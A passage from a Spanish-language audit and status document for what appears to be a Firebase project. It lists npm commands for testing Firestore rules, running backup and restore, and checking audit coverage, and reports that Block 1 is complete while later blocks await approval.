npm run test:rules  # reglas contra el emulador (91 pruebas)
npm run test:scripts# scripts de producción (28/28)
npm run audit:rules # TODAS las pruebas + tests/auditoria (215 pruebas, verde)
npm run audit:coverage
npm run backup:audit
npm run restore -- --project demo-hepa --from respaldos-auditoria/<fecha>
```

**Commit del Bloque 1:** higiene (índices canónicos, guard, manifiesto,
prueba flaky, documentación, `dist/` regenerado).

---

## 7. Estado

El Bloque 1 está aplicado y en verde; el detalle por bloque (archivos
cambiados, pruebas antes/después, lo que no se pudo verificar y el commit) vive
en `docs/AUDITORIA-CORRECCIONES.md`. Los Bloques 4 y 5 **esperan tu OK**
(propuesta escrita y diff de reglas respectivamente) antes de implementarse.
`firestore.rules` sigue **congelado**.

